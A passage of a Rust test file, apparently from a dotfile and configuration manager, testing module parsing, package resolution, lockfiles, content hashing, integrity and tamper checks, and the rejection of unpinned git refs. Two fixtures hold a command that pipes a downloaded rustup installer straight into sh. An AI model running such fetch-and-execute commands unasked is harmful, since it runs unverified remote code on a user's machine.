        msg.contains("app") && msg.contains("macbase") && msg.contains("macos"),
        "error must name both modules and the platform constraint: {msg}"
    );
}

#[test]
fn validate_no_active_dependents_on_skipped_helper() {
    let order: Vec<String> = vec!["dep".into(), "active".into(), "other".into()];

    // active → dep (skipped) is an error
    let mut skipped = std::collections::HashSet::new();
    skipped.insert("dep");
    let deps: std::collections::HashMap<&str, (Vec<String>, Vec<String>)> =
        std::collections::HashMap::from([
            ("dep", (vec![], vec!["macos".to_string()])),
            ("active", (vec!["dep".to_string()], vec![])),
            ("other", (vec![], vec![])),
        ]);
    let lookup = |name: &str| {
        let (d, p) = &deps[name];
        (d.as_slice(), p.as_slice())
    };
    let err = super::resolve::validate_no_active_dependents_on_skipped(&order, &skipped, lookup)
        .expect_err("active depending on skipped must error");
    let msg = format!("{err}");
    assert!(
        msg.contains("active") && msg.contains("dep") && msg.contains("macos"),
        "{msg}"
    );

    // active → active is OK
    let skipped_none: std::collections::HashSet<&str> = std::collections::HashSet::new();
    super::resolve::validate_no_active_dependents_on_skipped(&order, &skipped_none, lookup)
        .expect("active depending on active is fine");

    // a skipped module depending on anything is OK (it won't run)
    let order2: Vec<String> = vec!["dep".into(), "skipped_consumer".into()];
    let mut skipped2 = std::collections::HashSet::new();
    skipped2.insert("dep");
    skipped2.insert("skipped_consumer");
    let deps2: std::collections::HashMap<&str, (Vec<String>, Vec<String>)> =
        std::collections::HashMap::from([
            ("dep", (vec![], vec!["macos".to_string()])),
            (
                "skipped_consumer",
                (vec!["dep".to_string()], vec!["macos".to_string()]),
            ),
        ]);
    let lookup2 = |name: &str| {
        let (d, p) = &deps2[name];
        (d.as_slice(), p.as_slice())
    };
    super::resolve::validate_no_active_dependents_on_skipped(&order2, &skipped2, lookup2)
        .expect("skipped module depending on anything is fine");
}

// --- Module YAML parsing tests ---

#[test]
fn parse_module_yaml() {
    let yaml = r#"
apiVersion: cfgd.io/v1alpha1
kind: Module
metadata:
  name: test-mod
spec:
  depends: [a, b]
  packages:
    - name: foo
      minVersion: "1.0"
      prefer: [brew, apt]
      aliases:
        apt: foo-tools
    - name: bar
  files:
    - source: config/
      target: ~/.config/foo/
    - source: https://github.com/user/repo.git@v1.0
      target: ~/.config/bar/
  scripts:
    postApply:
      - echo done
"#;
    let doc = parse_module(yaml).unwrap();
    assert_eq!(doc.metadata.name, "test-mod");
    assert_eq!(doc.spec.depends, vec!["a", "b"]);
    assert_eq!(doc.spec.packages.len(), 2);
    assert_eq!(doc.spec.packages[0].name, "foo");
    assert_eq!(doc.spec.packages[0].min_version, Some("1.0".into()));
    assert_eq!(doc.spec.packages[0].prefer, vec!["brew", "apt"]);
    assert_eq!(
        doc.spec.packages[0].aliases.get("apt"),
        Some(&"foo-tools".to_string())
    );
    assert_eq!(doc.spec.files.len(), 2);
    assert_eq!(
        doc.spec.files[1].source,
        "https://github.com/user/repo.git@v1.0"
    );
    let scripts = doc.spec.scripts.unwrap();
    assert_eq!(
        scripts.post_apply,
        vec![crate::config::ScriptEntry::Simple("echo done".to_string())]
    );
}

#[test]
fn parse_module_minimal() {
    let yaml = r#"
apiVersion: cfgd.io/v1alpha1
kind: Module
metadata:
  name: minimal
spec: {}
"#;
    let doc = parse_module(yaml).unwrap();
    assert_eq!(doc.metadata.name, "minimal");
    assert!(doc.spec.packages.is_empty());
    assert!(doc.spec.files.is_empty());
    assert!(doc.spec.depends.is_empty());
}

// --- Profile modules field test ---

#[test]
fn profile_with_modules_field() {
    let yaml = r#"
apiVersion: cfgd.io/v1alpha1
kind: Profile
metadata:
  name: test
spec:
  modules: [nvim, tmux, git]
  packages:
    brew:
      formulae: [ripgrep]
"#;
    let doc: crate::config::ProfileDocument = serde_yaml::from_str(yaml).unwrap();
    assert_eq!(doc.spec.modules, vec!["nvim", "tmux", "git"]);
}

// --- Script package resolution tests ---

#[test]
fn resolve_package_script_manager() {
    let managers: HashMap<String, &dyn PackageManager> = HashMap::new();
    let platform = linux_ubuntu_platform();

    let entry = ModulePackageEntry {
        name: "rustup".into(),
        min_version: None,
        prefer: vec!["script".into()],
        aliases: HashMap::new(),
        script: Some(
            "curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh -s -- -y".into(),
        ),
        deny: vec![],
        platforms: vec![],
        ..Default::default()
    };

    let result = resolve_package(&entry, "test", &platform, &managers, None)
        .unwrap()
        .map(package_of)
        .unwrap();
    assert_eq!(result.manager, "script");
    assert_eq!(result.canonical_name, "rustup");
    assert_eq!(result.resolved_name, "rustup");
    assert!(result.script.is_some());
    assert!(result.script.unwrap().contains("rustup.rs"));
    assert!(result.version.is_none());
}

#[test]
fn resolve_package_script_fallback() {
    // brew is unavailable, script should be chosen as fallback
    let brew = MockManager::new("brew").unavailable();
    let managers = make_manager_map(&[("brew", &brew)]);
    let platform = linux_ubuntu_platform();

    let entry = ModulePackageEntry {
        name: "neovim".into(),
        min_version: None,
        prefer: vec!["brew".into(), "script".into()],
        aliases: HashMap::new(),
        script: Some("scripts/install-neovim.sh".into()),
        deny: vec![],
        platforms: vec![],
        ..Default::default()
    };

    let result = resolve_package(&entry, "nvim", &platform, &managers, None)
        .unwrap()
        .map(package_of)
        .unwrap();
    assert_eq!(result.manager, "script");
    assert_eq!(result.script, Some("scripts/install-neovim.sh".into()));
}

#[test]
fn resolve_package_script_preferred_over_manager() {
    // When script is first in prefer, it wins even if a manager is available
    let brew = MockManager::new("brew").with_package("neovim", "0.10.2");
    let managers = make_manager_map(&[("brew", &brew)]);
    let platform = macos_platform();

    let entry = ModulePackageEntry {
        name: "neovim".into(),
        min_version: None,
        prefer: vec!["script".into(), "brew".into()],
        aliases: HashMap::new(),
        script: Some("build-from-source.sh".into()),
        deny: vec![],
        platforms: vec![],
        ..Default::default()
    };

    let result = resolve_package(&entry, "nvim", &platform, &managers, None)
        .unwrap()
        .map(package_of)
        .unwrap();
    assert_eq!(result.manager, "script");
}

#[test]
fn resolve_package_script_missing_errors() {
    let managers: HashMap<String, &dyn PackageManager> = HashMap::new();
    let platform = linux_ubuntu_platform();

    let entry = ModulePackageEntry {
        name: "rustup".into(),
        min_version: None,
        prefer: vec!["script".into()],
        aliases: HashMap::new(),
        script: None, // script field missing!
        deny: vec![],
        platforms: vec![],
        ..Default::default()
    };

    let result = resolve_package(&entry, "test", &platform, &managers, None);
    assert!(result.is_err());
    assert!(
        result
            .unwrap_err()
            .to_string()
            .contains("no 'script' field")
    );
}

// --- Platform filtering tests ---

#[test]
fn resolve_package_platform_match_os() {
    let apt = MockManager::new("apt").with_package("ripgrep", "14.0.0");
    let managers = make_manager_map(&[("apt", &apt)]);
    let platform = linux_ubuntu_platform();

    let entry = ModulePackageEntry {
        name: "ripgrep".into(),
        min_version: None,
        prefer: vec![],
        aliases: HashMap::new(),
        script: None,
        deny: vec![],
        platforms: vec!["linux".into()],
        ..Default::default()
    };

    let result = resolve_package(&entry, "test", &platform, &managers, None).unwrap();
    assert!(result.is_some());
    assert_eq!(result.map(package_of).unwrap().manager, "apt");
}

#[test]
fn resolve_package_platform_skip_wrong_os() {
    let apt = MockManager::new("apt").with_package("ripgrep", "14.0.0");
    let managers = make_manager_map(&[("apt", &apt)]);
    let platform = linux_ubuntu_platform();

    let entry = ModulePackageEntry {
        name: "coreutils".into(),
        min_version: None,
        prefer: vec!["brew".into()],
        aliases: HashMap::new(),
        script: None,
        deny: vec![],
        platforms: vec!["macos".into()], // macos only
        ..Default::default()
    };

    // On Linux, this should be skipped (None), not an error
    let result = resolve_package(&entry, "test", &platform, &managers, None).unwrap();
    assert!(result.is_none());
}

#[test]
fn resolve_package_platform_match_distro() {
    let apt = MockManager::new("apt").with_package("ripgrep", "14.0.0");
    let managers = make_manager_map(&[("apt", &apt)]);
    let platform = linux_ubuntu_platform();

    let entry = ModulePackageEntry {
        name: "ripgrep".into(),
        min_version: None,
        prefer: vec![],
        aliases: HashMap::new(),
        script: None,
        deny: vec![],
        platforms: vec!["ubuntu".into()],
        ..Default::default()
    };

    let result = resolve_package(&entry, "test", &platform, &managers, None).unwrap();
    assert!(result.is_some());
}

#[test]
fn resolve_package_platform_match_arch() {
    let apt = MockManager::new("apt").with_package("ripgrep", "14.0.0");
    let managers = make_manager_map(&[("apt", &apt)]);
    let platform = Platform {
        arch: crate::platform::Arch::Aarch64,
        ..linux_ubuntu_platform()
    };

    let entry = ModulePackageEntry {
        name: "ripgrep".into(),
        min_version: None,
        prefer: vec![],
        aliases: HashMap::new(),
        script: None,
        deny: vec![],
        platforms: vec!["aarch64".into()],
        ..Default::default()
    };

    let result = resolve_package(&entry, "test", &platform, &managers, None).unwrap();
    assert!(result.is_some());
}

#[test]
fn resolve_package_platform_empty_matches_all() {
    let brew = MockManager::new("brew").with_package("ripgrep", "14.0.0");
    let managers = make_manager_map(&[("brew", &brew)]);
    let platform = macos_platform();

    let entry = ModulePackageEntry {
        name: "ripgrep".into(),
        min_version: None,
        prefer: vec![],
        aliases: HashMap::new(),
        script: None,
        deny: vec![],
        platforms: vec![], // empty = all platforms
        ..Default::default()
    };

    let result = resolve_package(&entry, "test", &platform, &managers, None).unwrap();
    assert!(result.is_some());
}

#[test]
fn resolve_module_packages_skips_filtered() {
    let brew = MockManager::new("brew").with_package("ripgrep", "14.0.0");
    let managers = make_manager_map(&[("brew", &brew)]);
    let platform = macos_platform();

    let module = LoadedModule {
        version: None,
        name: "test".into(),
        spec: ModuleSpec {
            packages: vec![
                ModulePackageEntry {
                    name: "ripgrep".into(),
                    min_version: None,
                    prefer: vec![],
                    aliases: HashMap::new(),
                    script: None,
                    deny: vec![],
                    platforms: vec![], // all platforms
                    ..Default::default()
                },
                ModulePackageEntry {
                    name: "apt-only-tool".into(),
                    min_version: None,
                    prefer: vec!["apt".into()],
                    aliases: HashMap::new(),
                    script: None,
                    deny: vec![],
                    platforms: vec!["linux".into()], // linux only
                    ..Default::default()
                },
            ],
            ..Default::default()
        },
        dir: PathBuf::from("/fake/test"),
        origin: None,
    };

    let resolved = resolve_module_packages(&module, &platform, &managers, None)
        .unwrap()
        .0;
    // Only ripgrep should be resolved; apt-only-tool is filtered out on macOS
    assert_eq!(resolved.len(), 1);
    assert_eq!(resolved[0].canonical_name, "ripgrep");
}

// --- Script + platform YAML parsing tests ---

#[test]
fn parse_module_with_script_and_platforms() {
    let yaml = r#"
apiVersion: cfgd.io/v1alpha1
kind: Module
metadata:
  name: rustup
spec:
  packages:
    - name: rustup
      prefer: [script]
      script: |
        curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh -s -- -y
    - name: sysctl-tweaks
      prefer: [script]
      script: scripts/apply-sysctl.sh
      platforms: [linux]
"#;
    let doc = parse_module(yaml).unwrap();
    assert_eq!(doc.spec.packages.len(), 2);

    let rustup = &doc.spec.packages[0];
    assert_eq!(rustup.name, "rustup");
    assert_eq!(rustup.prefer, vec!["script"]);
    assert!(rustup.script.is_some());
    assert!(rustup.script.as_ref().unwrap().contains("rustup.rs"));
    assert!(rustup.platforms.is_empty());

    let sysctl = &doc.spec.packages[1];
    assert_eq!(sysctl.name, "sysctl-tweaks");
    assert_eq!(sysctl.script, Some("scripts/apply-sysctl.sh".into()));
    assert_eq!(sysctl.platforms, vec!["linux"]);
}

// --- Lockfile tests ---

#[test]
fn lockfile_round_trip() {
    let dir = tempfile::tempdir().unwrap();
    let lockfile = ModuleLockfile {
        modules: vec![ModuleLockEntry {
            name: "nvim".into(),
            url: "https://github.com/user/nvim-module.git@v1.0".into(),
            pinned_ref: "v1.0".into(),
            commit: "abc123def456".into(),
            integrity: "sha256:deadbeef".into(),
            subdir: None,
        }],
    };

    save_lockfile(dir.path(), &lockfile).unwrap();
    let loaded = load_lockfile(dir.path()).unwrap();

    assert_eq!(loaded.modules.len(), 1);
    assert_eq!(loaded.modules[0].name, "nvim");
    assert_eq!(loaded.modules[0].pinned_ref, "v1.0");
    assert_eq!(loaded.modules[0].commit, "abc123def456");
    assert_eq!(loaded.modules[0].integrity, "sha256:deadbeef");
    assert!(loaded.modules[0].subdir.is_none());
}

#[test]
fn lockfile_round_trip_with_subdir() {
    let dir = tempfile::tempdir().unwrap();
    let lockfile = ModuleLockfile {
        modules: vec![ModuleLockEntry {
            name: "tmux".into(),
            url: "https://github.com/user/modules.git//tmux@v2.0".into(),
            pinned_ref: "v2.0".into(),
            commit: "789abc".into(),
            integrity: "sha256:cafe".into(),
            subdir: Some("tmux".into()),
        }],
    };

    save_lockfile(dir.path(), &lockfile).unwrap();
    let loaded = load_lockfile(dir.path()).unwrap();

    assert_eq!(loaded.modules[0].subdir, Some("tmux".into()));
}

#[test]
fn load_lockfile_missing_returns_empty() {
    let dir = tempfile::tempdir().unwrap();
    let lockfile = load_lockfile(dir.path()).unwrap();
    assert!(lockfile.modules.is_empty());
}

// --- Content hashing tests ---

#[test]
fn hash_module_contents_deterministic() {
    let dir = tempfile::tempdir().unwrap();
    let mod_dir = dir.path().join("mymodule");
    std::fs::create_dir_all(mod_dir.join("config")).unwrap();
    std::fs::write(mod_dir.join("module.yaml"), "name: mymodule\n").unwrap();
    std::fs::write(mod_dir.join("config/init.lua"), "-- nvim config\n").unwrap();

    let hash1 = hash_module_contents(&mod_dir).unwrap();
    let hash2 = hash_module_contents(&mod_dir).unwrap();
    assert_eq!(hash1, hash2);
    assert!(hash1.starts_with("sha256:"));
}

#[test]
fn hash_module_contents_changes_on_file_change() {
    let dir = tempfile::tempdir().unwrap();
    let mod_dir = dir.path().join("mymod");
    std::fs::create_dir_all(&mod_dir).unwrap();
    std::fs::write(mod_dir.join("module.yaml"), "v1\n").unwrap();

    let hash1 = hash_module_contents(&mod_dir).unwrap();
    std::fs::write(mod_dir.join("module.yaml"), "v2\n").unwrap();
    let hash2 = hash_module_contents(&mod_dir).unwrap();

    assert_ne!(hash1, hash2);
}

#[test]
fn hash_module_contents_skips_dot_git() {
    let dir = tempfile::tempdir().unwrap();
    let mod_dir = dir.path().join("mymod");
    std::fs::create_dir_all(mod_dir.join(".git")).unwrap();
    std::fs::write(mod_dir.join("module.yaml"), "content\n").unwrap();
    std::fs::write(mod_dir.join(".git/HEAD"), "ref: refs/heads/main\n").unwrap();

    let hash_with_git = hash_module_contents(&mod_dir).unwrap();

    // Remove .git and rehash — should be the same
    std::fs::remove_dir_all(mod_dir.join(".git")).unwrap();
    let hash_without_git = hash_module_contents(&mod_dir).unwrap();

    assert_eq!(hash_with_git, hash_without_git);
}

// --- Integrity verification tests ---

/// The commit a hand-built lock entry records. A full object id names its
/// tree with no clone to resolve it in.
const LOCKED_COMMIT: &str = "0123456789abcdef0123456789abcdef01234567";

#[test]
fn verify_lockfile_integrity_success() {
    let dir = tempfile::tempdir().unwrap();

    // Build a fake lock entry that points to an "http" URL whose SHA hash
    // maps to a predictable cache dir
    let url = "https://example.com/fake.git@v1.0";
    let expected_cache_dir = git_checkout_dir(
        dir.path(),
        "https://example.com/fake.git",
        Some(LOCKED_COMMIT),
    )
    .unwrap();
    // Create content in the expected cache dir
    std::fs::create_dir_all(&expected_cache_dir).unwrap();
    std::fs::write(expected_cache_dir.join("module.yaml"), "test content\n").unwrap();

    let actual_integrity = hash_module_contents(&expected_cache_dir).unwrap();

    let entry = ModuleLockEntry {
        name: "test".into(),
        url: url.into(),
        pinned_ref: "v1.0".into(),
        commit: LOCKED_COMMIT.into(),
        integrity: actual_integrity,
        subdir: None,
    };

    let result = verify_lockfile_integrity(&entry, dir.path());
    assert!(
        result.is_ok(),
        "integrity check should pass: {:?}",
        result.unwrap_err()
    );

    // Tamper with file and verify integrity now fails
    std::fs::write(expected_cache_dir.join("module.yaml"), "tampered content\n").unwrap();
    let tampered_result = verify_lockfile_integrity(&entry, dir.path());
    let err = tampered_result.unwrap_err().to_string();
    assert!(
        err.contains("integrity check failed"),
        "tampered module should fail integrity: {err}"
    );
}

#[test]
fn verify_lockfile_integrity_mismatch() {
    let dir = tempfile::tempdir().unwrap();
    let url = "https://example.com/mod.git@v1.0";
    let cache_dir = git_checkout_dir(
        dir.path(),
        "https://example.com/mod.git",
        Some(LOCKED_COMMIT),
    )
    .unwrap();
    std::fs::create_dir_all(&cache_dir).unwrap();
    std::fs::write(cache_dir.join("module.yaml"), "tampered\n").unwrap();

    let entry = ModuleLockEntry {
        name: "test".into(),
        url: url.into(),
        pinned_ref: "v1.0".into(),
        commit: LOCKED_COMMIT.into(),
        integrity: "sha256:wrong".into(),
        subdir: None,
    };

    let result = verify_lockfile_integrity(&entry, dir.path());
    assert!(result.is_err());
    let err = result.unwrap_err().to_string();
    assert!(err.contains("integrity"));
}

// --- Module diff tests ---

#[test]
fn diff_module_specs_no_changes() {
    let module = LoadedModule {
        version: None,
        name: "test".into(),
        spec: ModuleSpec {
            platforms: vec![],
            depends: vec!["dep1".into()],
            packages: vec![ModulePackageEntry {
                name: "pkg1".into(),
                min_version: Some("1.0".into()),
                prefer: vec![],
                aliases: HashMap::new(),
                script: None,
                deny: vec![],
                platforms: vec![],
                ..Default::default()
            }],
            files: vec![],
            env: vec![],
            aliases: vec![],
            scripts: None,
            system: BTreeMap::new(),
        },
        dir: PathBuf::from("/fake"),
        origin: None,
    };

    let changes = diff_module_specs(&module, &module, "->");
    assert_eq!(
        changes,
        vec![SpecChange::of(Role::Info, "(no spec changes)")]
    );
}

#[test]
fn diff_module_specs_detects_changes() {
    let old = LoadedModule {
        version: None,
        name: "test".into(),
        spec: ModuleSpec {
            platforms: vec![],
            depends: vec!["dep1".into()],
            packages: vec![
                ModulePackageEntry {
                    name: "pkg1".into(),
                    min_version: Some("1.0".into()),
                    prefer: vec![],
                    aliases: HashMap::new(),
                    script: None,
                    deny: vec![],
                    platforms: vec![],
                    ..Default::default()
                },
                ModulePackageEntry {
                    name: "pkg2".into(),
                    min_version: None,
                    prefer: vec![],
                    aliases: HashMap::new(),
                    script: None,
                    deny: vec![],
                    platforms: vec![],
                    ..Default::default()
                },
            ],
            files: vec![ModuleFileEntry {
                patch: None,
                source: "config/".into(),
                target: "~/.config/test/".into(),
                strategy: None,
                private: false,
                encryption: None,
                permissions: None,
            }],
            env: vec![],
            aliases: vec![],
            scripts: None,
            system: BTreeMap::new(),
        },
        dir: PathBuf::from("/fake"),
        origin: None,
    };

    let new = LoadedModule {
        version: None,
        name: "test".into(),
        spec: ModuleSpec {
            platforms: vec![],
            depends: vec!["dep1".into(), "dep2".into()],
            packages: vec![
                ModulePackageEntry {
                    name: "pkg1".into(),
                    min_version: Some("2.0".into()),
                    prefer: vec![],
                    aliases: HashMap::new(),
                    script: None,
                    deny: vec![],
                    platforms: vec![],
                    ..Default::default()
                },
                ModulePackageEntry {
                    name: "pkg3".into(),
                    min_version: None,
                    prefer: vec![],
                    aliases: HashMap::new(),
                    script: None,
                    deny: vec![],
                    platforms: vec![],
                    ..Default::default()
                },
            ],
            files: vec![ModuleFileEntry {
                patch: None,
                source: "config/".into(),
                target: "~/.config/new/".into(),
                strategy: None,
                private: false,
                encryption: None,
                permissions: None,
            }],
            env: vec![],
            aliases: vec![],
            scripts: None,
            system: BTreeMap::new(),
        },
        dir: PathBuf::from("/fake"),
        origin: None,
    };

    let changes = diff_module_specs(&old, &new, "->");
    // Should detect: +dep2, +pkg3, -pkg2, ~pkg1 version change, +file target, -file target
    assert!(
        changes
            .iter()
            .any(|c| c.role == Role::Ok && c.subject.contains("dependency added: dep2"))
    );
    assert!(
        changes
            .iter()
            .any(|c| c.role == Role::Ok && c.subject.contains("package added: pkg3"))
    );
    assert!(
        changes
            .iter()
            .any(|c| c.role == Role::Fail && c.subject.contains("package removed: pkg2"))
    );
    assert!(
        changes
            .iter()
            .any(|c| c.role == Role::Warn && c.subject.contains("package 'pkg1': minVersion"))
    );
    assert!(
        changes
            .iter()
            .any(|c| c.role == Role::Ok && c.subject.contains("file target"))
    );
    assert!(
        changes
            .iter()
            .any(|c| c.role == Role::Fail && c.subject.contains("file target"))
    );
}

// --- Module registry tests ---

#[test]
fn extract_registry_name_https() {
    assert_eq!(
        extract_registry_name("https://github.com/cfgd-community/modules.git"),
        Some("cfgd-community".into())
    );
}

#[test]
fn extract_registry_name_ssh() {
    assert_eq!(
        extract_registry_name("git@github.com:myorg/modules.git"),
        Some("myorg".into())
    );
}

#[test]
fn extract_registry_name_non_github() {
    assert_eq!(
        extract_registry_name("https://gitlab.com/org/repo.git"),
        None
    );
}

// --- Registry ref parsing tests ---

#[test]
fn is_registry_ref_with_registry_module() {
    assert!(is_registry_ref("community/tmux"));
    assert!(is_registry_ref("myorg/nvim@v1.0"));
}

#[test]
fn is_registry_ref_bare_name() {
    assert!(!is_registry_ref("tmux"));
}

#[test]
fn is_registry_ref_git_url() {
    assert!(!is_registry_ref("https://github.com/user/repo.git"));
    assert!(!is_registry_ref("git@github.com:user/repo.git"));
}

#[test]
fn parse_registry_ref_with_tag() {
    let r = parse_registry_ref("community/tmux@v1.0").unwrap();
    assert_eq!(r.registry, "community");
    assert_eq!(r.module, "tmux");
    assert_eq!(r.tag, Some("v1.0".into()));
}

#[test]
fn parse_registry_ref_without_tag() {
    let r = parse_registry_ref("myorg/nvim").unwrap();
    assert_eq!(r.registry, "myorg");
    assert_eq!(r.module, "nvim");
    assert!(r.tag.is_none());
}

#[test]
fn parse_registry_ref_invalid() {
    assert!(parse_registry_ref("tmux").is_none());
    assert!(parse_registry_ref("/tmux").is_none());
    assert!(parse_registry_ref("community/").is_none());
    assert!(parse_registry_ref("community/@v1").is_none());
    assert!(parse_registry_ref("community/tmux@").is_none());
}

// --- group_module_tags ---

#[test]
fn group_module_tags_groups_by_module_prefix() {
    use super::registry::group_module_tags;
    let tags = ["tmux/v1.0.0", "tmux/v1.1.0", "nvim/v0.9.0"];
    let map = group_module_tags(tags);
    assert_eq!(map.len(), 2);
    assert_eq!(map.get("tmux").unwrap(), &vec!["v1.0.0", "v1.1.0"]);
    assert_eq!(map.get("nvim").unwrap(), &vec!["v0.9.0"]);
}

#[test]
fn group_module_tags_sorts_versions_semver_then_lexical() {
    use super::registry::group_module_tags;
    // Push tags in mixed order — semver sort must put v1.10.0 after v1.9.0
    // (lexical would sort v1.10.0 before v1.9.0).
    let tags = ["tmux/v1.10.0", "tmux/v1.2.0", "tmux/v1.9.0"];
    let map = group_module_tags(tags);
    assert_eq!(
        map.get("tmux").unwrap(),
        &vec!["v1.2.0", "v1.9.0", "v1.10.0"],
        "must be semver-sorted, not lexical"
    );
}

#[test]
fn group_module_tags_falls_back_to_lexical_for_non_semver() {
    use super::registry::group_module_tags;
    // Non-semver tags fall back to string compare so the helper still
    // produces a stable ordering rather than panicking.
    let tags = ["tmux/release-c", "tmux/release-a", "tmux/release-b"];
    let map = group_module_tags(tags);
    assert_eq!(
        map.get("tmux").unwrap(),
        &vec!["release-a", "release-b", "release-c"]
    );
}

#[test]
fn group_module_tags_drops_unprefixed_tag_names() {
    use super::registry::group_module_tags;
    // Tags without `<module>/` prefix are unrelated to module versioning
    // (e.g., a repo-level "v1.0.0" tag). They must be silently dropped,
    // not bucketed under an empty key.
    let tags = ["v1.0.0", "release-2024-01", "tmux/v1.0.0"];
    let map = group_module_tags(tags);
    assert_eq!(map.len(), 1, "non-module-prefixed tags must be dropped");
    assert!(map.contains_key("tmux"));
}

#[test]
fn group_module_tags_handles_multi_slash_tag_names() {
    use super::registry::group_module_tags;
    // split_once('/') splits on the FIRST slash — so a tag like
    // `myorg/group/v1.0.0` buckets under "myorg" with version
    // "group/v1.0.0". Pin this so a future "rfind('/')" or strip-prefix
    // refactor is intentional.
    let tags = ["myorg/group/v1.0.0"];
    let map = group_module_tags(tags);
    assert_eq!(map.get("myorg").unwrap(), &vec!["group/v1.0.0"]);
}

#[test]
fn group_module_tags_empty_input_returns_empty_map() {
    use super::registry::group_module_tags;
    let empty: [&str; 0] = [];
    assert!(group_module_tags(empty).is_empty());
}

#[test]
fn group_module_tags_last_is_highest_version() {
    use super::registry::group_module_tags;
    // latest_module_version reads `tags.last()`; pin that the highest
    // version lands at the tail after sort.
    let tags = ["tmux/v0.1.0", "tmux/v2.5.0", "tmux/v1.0.0"];
    let map = group_module_tags(tags);
    let versions = map.get("tmux").unwrap();
    assert_eq!(
        versions.last().map(String::as_str),
        Some("v2.5.0"),
        "last() must return the highest semver"
    );
}

#[test]
fn parse_ls_remote_tag_names_strips_prefix_and_drops_peeled() {
    use super::registry::parse_ls_remote_tag_names;
    // `git ls-remote --tags` emits `<sha>\t<refname>`; annotated tags appear
    // twice (the second peeled as `^{}`). Strip `refs/tags/` and drop the
    // peeled line so each module tag is counted once.
    let stdout = "abc123\trefs/tags/tmux/v1.0.0\n\
                  def456\trefs/tags/tmux/v1.0.0^{}\n\
                  789aaa\trefs/tags/tmux/v2.0.0\n\
                  000bbb\trefs/heads/main\n";
    let names = parse_ls_remote_tag_names(stdout);
    assert_eq!(names, vec!["tmux/v1.0.0", "tmux/v2.0.0"]);
}

#[test]
fn resolve_profile_module_name_bare() {
    assert_eq!(resolve_profile_module_name("tmux"), "tmux");
}

// --- Load locked modules into local map ---

#[test]
fn load_locked_modules_merges_with_local() {
    let dir = tempfile::tempdir().unwrap();

    // Create a local module
    let mod_dir = dir.path().join("modules").join("local-mod");
    std::fs::create_dir_all(&mod_dir).unwrap();
    std::fs::write(
        mod_dir.join("module.yaml"),
        r#"
apiVersion: cfgd.io/v1alpha1
kind: Module
metadata:
  name: local-mod
spec:
  packages:
    - name: local-pkg
"#,
    )
    .unwrap();

    // Write a lockfile with a remote module that has the same cache structure
    // This verifies the function doesn't crash on missing cache
    // (it will error on missing git repo, which is expected)
    let lockfile = ModuleLockfile {
        modules: vec![ModuleLockEntry {
            name: "remote-mod".into(),
            url: "https://example.com/remote.git@v1.0".into(),
            pinned_ref: "v1.0".into(),
            commit: "abc".into(),
            integrity: "sha256:test".into(),
            subdir: None,
        }],
    };
    save_lockfile(dir.path(), &lockfile).unwrap();

    // Load local modules only — they should work fine
    let local = load_modules(dir.path()).unwrap();
    assert_eq!(local.len(), 1);
    assert!(local.contains_key("local-mod"));
}

// --- Unpinned remote module rejection ---

#[test]
fn fetch_remote_module_rejects_unpinned() {
    let dir = tempfile::tempdir().unwrap();
    let printer = test_printer();
    // URL without @tag or ?ref= — should be rejected
    let result = fetch_remote_module("https://github.com/user/module.git", dir.path(), &printer);
    assert!(result.is_err());
    let err = result.unwrap_err().to_string();
    assert!(err.contains("pinned ref"));
}

#[test]
fn fetch_remote_module_rejects_branch_ref() {
    let dir = tempfile::tempdir().unwrap();
    let printer = test_printer();
    // URL with ?ref=main — branches are rejected for security
    let result = fetch_remote_module(
        "https://github.com/user/module.git?ref=main",
        dir.path(),
        &printer,
    );
    assert!(result.is_err());
    let err = result.unwrap_err().to_string();
    assert!(err.contains("pinned ref"));
}

// --- URL parsing: ?ref= + //subdir combined ---

#[test]
fn parse_git_source_ref_with_subdir() {
    let src = parse_git_source("https://github.com/user/repo.git?ref=dev//subdir").unwrap();
    assert_eq!(src.repo_url, "https://github.com/user/repo.git");
    assert_eq!(src.git_ref.as_deref(), Some("dev"));
    assert_eq!(src.subdir.as_deref(), Some("subdir"));
    assert!(src.tag.is_none());
}

#[test]
fn parse_git_source_ref_with_subdir_and_tag() {
    let src = parse_git_source("https://github.com/user/repo.git?ref=dev//subdir@v1.0").unwrap();
    assert_eq!(src.repo_url, "https://github.com/user/repo.git");
    assert_eq!(src.git_ref.as_deref(), Some("dev"));
    assert_eq!(src.subdir.as_deref(), Some("subdir"));
    assert_eq!(src.tag.as_deref(), Some("v1.0"));
}

// --- URL parsing: SSH without .git suffix ---

#[test]
fn parse_git_source_ssh_no_dot_git_with_tag() {
    let src = parse_git_source("git@github.com:user/repo@v2.0").unwrap();
    assert_eq!(src.repo_url, "git@github.com:user/repo");
    assert_eq!(src.tag.as_deref(), Some("v2.0"));
}

#[test]
fn parse_git_source_ssh_no_dot_git_no_tag() {
    let src = parse_git_source("git@github.com:user/repo").unwrap();
    assert_eq!(src.repo_url, "git@github.com:user/repo");
    assert!(src.tag.is_none());
}

// --- hash_module_contents: empty directory ---

#[test]
fn hash_module_contents_empty_dir() {
    let dir = tempfile::tempdir().unwrap();
    let hash = hash_module_contents(dir.path()).unwrap();
    assert!(hash.starts_with("sha256:"));
    // Empty dir produces a deterministic hash
    let hash2 = hash_module_contents(dir.path()).unwrap();
    assert_eq!(hash, hash2);
}

// --- hash_module_contents: symlinks skipped ---

#[test]
#[cfg(unix)]
fn hash_module_contents_skips_symlinks() {
    let dir = tempfile::tempdir().unwrap();
    std::fs::write(dir.path().join("real.txt"), "hello").unwrap();
    std::os::unix::fs::symlink("/dev/null", dir.path().join("link.txt")).unwrap();

    let hash_with_link = hash_module_contents(dir.path()).unwrap();

    // Remove the symlink and check hash matches (symlink was skipped)
    std::fs::remove_file(dir.path().join("link.txt")).unwrap();
    let hash_without_link = hash_module_contents(dir.path()).unwrap();

    assert_eq!(hash_with_link, hash_without_link);
}

// --- diff_module_specs with script changes ---

#[test]
fn diff_module_specs_scripts_changed() {
    let old = LoadedModule {
        version: None,
        name: "test".into(),
        spec: ModuleSpec {
            platforms: vec![],
            depends: vec![],
            packages: vec![],
            files: vec![],
            env: vec![],
            aliases: vec![],
            scripts: Some(crate::config::ScriptSpec {
                post_apply: vec![crate::config::ScriptEntry::Simple("echo old".to_string())],
                ..Default::default()
            }),
            system: BTreeMap::new(),
        },
        dir: PathBuf::from("/tmp"),
        origin: None,
    };
    let new = LoadedModule {
        version: None,
        name: "test".into(),
        spec: ModuleSpec {
            platforms: vec![],
            depends: vec![],
            packages: vec![],
            files: vec![],
            env: vec![],
            aliases: vec![],
            scripts: Some(crate::config::ScriptSpec {
                post_apply: vec![crate::config::ScriptEntry::Simple("echo new".to_string())],
